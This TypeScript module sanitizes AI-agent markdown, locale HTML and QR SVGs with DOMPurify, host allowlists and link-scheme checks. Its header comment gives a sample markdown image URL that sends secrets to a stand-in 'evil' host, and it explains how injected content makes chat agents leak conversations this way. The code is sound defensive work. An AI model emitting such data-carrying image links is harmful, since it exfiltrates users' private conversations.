/**
 * Render-surface security helpers for agent-authored markdown, locale HTML
 * formatting, and generated QR SVGs.
 *
 * Agent replies are attacker-influenceable (web search results, YouTube titles,
 * lyrics). A markdown image is a silent GET, so `![](https://evil/?d=<secrets>)`
 * exfiltrates the conversation the moment it renders — the same bug class fixed
 * in ChatGPT, Claude, Bard and Copilot Chat. The CSP `img-src` allowlist is the
 * hard control; this module is the defence-in-depth layer that also strips the
 * data-carrying query string.
 */

import DOMPurify from 'dompurify'

/** Hosts (and their subdomains) allowed to serve images in agent output. */
export const ALLOWED_IMAGE_HOSTS = [
  'mzstatic.com', // iTunes / Apple Music artwork (also used by Shazam)
  'shazam.com',
  'ytimg.com', // YouTube thumbnails
  'ggpht.com', // YouTube channel avatars
  'coverartarchive.org',
  'archive.org', // Cover Art Archive redirect target
  'loremflickr.com',
  'picsum.photos',
] as const

const SAFE_DATA_IMAGE_RE =
  /^data:image\/(?:png|jpe?g|gif|webp|avif|bmp|x-icon|vnd\.microsoft\.icon)[;,]/i

export const LOCALE_HTML_ALLOWED_TAGS = ['strong'] as const

export const MARKDOWN_ALLOWED_TAGS = [
  'p',
  'br',
  'strong',
  'em',
  'code',
  'pre',
  'ul',
  'ol',
  'li',
  'a',
  'h1',
  'h2',
  'h3',
  'h4',
  'h5',
  'h6',
  'table',
  'thead',
  'tbody',
  'tr',
  'th',
  'td',
  'blockquote',
  'span',
  'del',
  'hr',
  'img',
] as const

export const MARKDOWN_ALLOWED_ATTR = [
  'href',
  'target',
  'rel',
  'class',
  'src',
  'alt',
  'width',
  'height',
  'loading',
  'referrerpolicy',
] as const

type PurifierInstance = typeof DOMPurify
type PurifierFactory = (win: unknown) => PurifierInstance

const basePurifiers = new WeakMap<object, PurifierInstance>()
const markdownPurifiers = new WeakMap<object, PurifierInstance>()

function getTargetWindow(explicitWindow?: unknown): object | null {
  if (explicitWindow && typeof explicitWindow === 'object') return explicitWindow
  if (typeof globalThis !== 'undefined' && 'window' in globalThis && globalThis.window) {
    return globalThis.window
  }
  return null
}

function createIsolatedPurifier(win: object): PurifierInstance | null {
  if (typeof DOMPurify === 'function') {
    const inst = (DOMPurify as unknown as PurifierFactory)(win)
    if (inst && typeof inst.sanitize === 'function' && inst.isSupported !== false) {
      return inst
    }
  }
  if (typeof (DOMPurify as unknown as { sanitize?: unknown }).sanitize === 'function') {
    return DOMPurify
  }
  return null
}

function getBasePurifier(explicitWindow?: unknown): PurifierInstance | null {
  const win = getTargetWindow(explicitWindow)
  if (!win) return null
  const cached = basePurifiers.get(win)
  if (cached) return cached
  const inst = createIsolatedPurifier(win)
  if (inst) basePurifiers.set(win, inst)
  return inst
}

function getMarkdownPurifier(explicitWindow?: unknown): PurifierInstance | null {
  const win = getTargetWindow(explicitWindow)
  if (!win) return null
  const cached = markdownPurifiers.get(win)
  if (cached) return cached
  const inst = createIsolatedPurifier(win)
  if (!inst) return null
  inst.addHook('afterSanitizeAttributes', (node: Element) => {
    if (node.tagName === 'IMG') {
      const safe = sanitizeImageUrl(node.getAttribute('src') || '')
      if (!safe) {
        node.removeAttribute('src')
        node.remove()
        return
      }
      node.setAttribute('src', safe)
      node.setAttribute('loading', 'lazy')
      node.setAttribute('referrerpolicy', 'no-referrer')
    }
    if (node.tagName === 'A' && node.hasAttribute('href')) {
      const safe = safeExternalHref(node.getAttribute('href'))
      if (!safe) {
        node.removeAttribute('href')
        node.removeAttribute('target')
        node.removeAttribute('rel')
      } else {
        node.setAttribute('href', safe)
        node.setAttribute('rel', 'noopener noreferrer')
        if (node.hasAttribute('target') && node.getAttribute('target') !== '_blank') {
          node.removeAttribute('target')
        }
      }
    }
  })
  markdownPurifiers.set(win, inst)
  return inst
}

export function isAllowedImageHost(hostname: string): boolean {
  const host = hostname.trim().toLowerCase().replace(/\.$/, '')
  return ALLOWED_IMAGE_HOSTS.some((allowed) => host === allowed || host.endsWith('.' + allowed))
}

/**
 * Return a safe `src` for an agent-supplied image, or `null` if it must be
 * dropped. Inline raster `data:image/*` (excluding `svg+xml`) is kept; everything
 * else must be https on an allowlisted host, and loses its query/fragment.
 */
export function sanitizeImageUrl(src: string): string | null {
  if (!src) return null
  if (SAFE_DATA_IMAGE_RE.test(src)) return src
  try {
    const url = new URL(src)
    if (url.protocol !== 'https:') return null
    if (!isAllowedImageHost(url.hostname)) return null
    url.search = ''
    url.hash = ''
    return url.toString()
  } catch {
    return null
  }
}

/**
 * Return a safe external URL (`http:` or `https:`) for `<a href=...>`, or
 * `null` if the string is missing, malformed, or uses a dangerous scheme
 * (`javascript:`, `data:`, `vbscript:`, `file:`, etc.).
 */
export function safeExternalHref(raw?: string | null): string | null {
  if (!raw || typeof raw !== 'string') return null
  const trimmed = raw.trim()
  if (!trimmed) return null
  try {
    const url = new URL(trimmed)
    if (url.protocol !== 'https:' && url.protocol !== 'http:') return null
    return url.toString()
  } catch {
    return null
  }
}

/**
 * Sanitize generated QR SVG markup with DOMPurify's SVG profile (no SVG filters
 * or scripts), preserving crispEdges/viewBox/path styling. Fails closed to `''`
 * outside a DOM environment.
 */
export function sanitizeQrSvg(svg: string, explicitWindow?: unknown): string {
  if (!svg) return ''
  const purifier = getBasePurifier(explicitWindow)
  if (!purifier) return ''
  return purifier.sanitize(svg, { USE_PROFILES: { svg: true } })
}

/**
 * Sanitize localized UI helper strings allowing only the benign formatting tags
 * used in locale dictionaries (`<strong>`) and zero attributes.
 */
export function sanitizeLocaleHtml(html: string, explicitWindow?: unknown): string {
  if (!html) return ''
  const purifier = getBasePurifier(explicitWindow)
  if (!purifier) return ''
  return purifier.sanitize(html, {
    ALLOWED_TAGS: [...LOCALE_HTML_ALLOWED_TAGS],
    ALLOWED_ATTR: [],
    ALLOW_DATA_ATTR: false,
  })
}

/**
 * Sanitize HTML produced from agent/user chat markdown using an isolated
 * DOMPurify instance with allowlisted tags/attrs, host-checked lazy images,
 * and `http(s):`-only links.
 */
export function sanitizeMarkdownHtml(rawHtml: string, explicitWindow?: unknown): string {
  if (!rawHtml) return ''
  const purifier = getMarkdownPurifier(explicitWindow)
  if (!purifier) return ''
  return purifier.sanitize(rawHtml, {
    ALLOWED_TAGS: [...MARKDOWN_ALLOWED_TAGS],
    ALLOWED_ATTR: [...MARKDOWN_ALLOWED_ATTR],
    ALLOW_DATA_ATTR: false,
  })
}
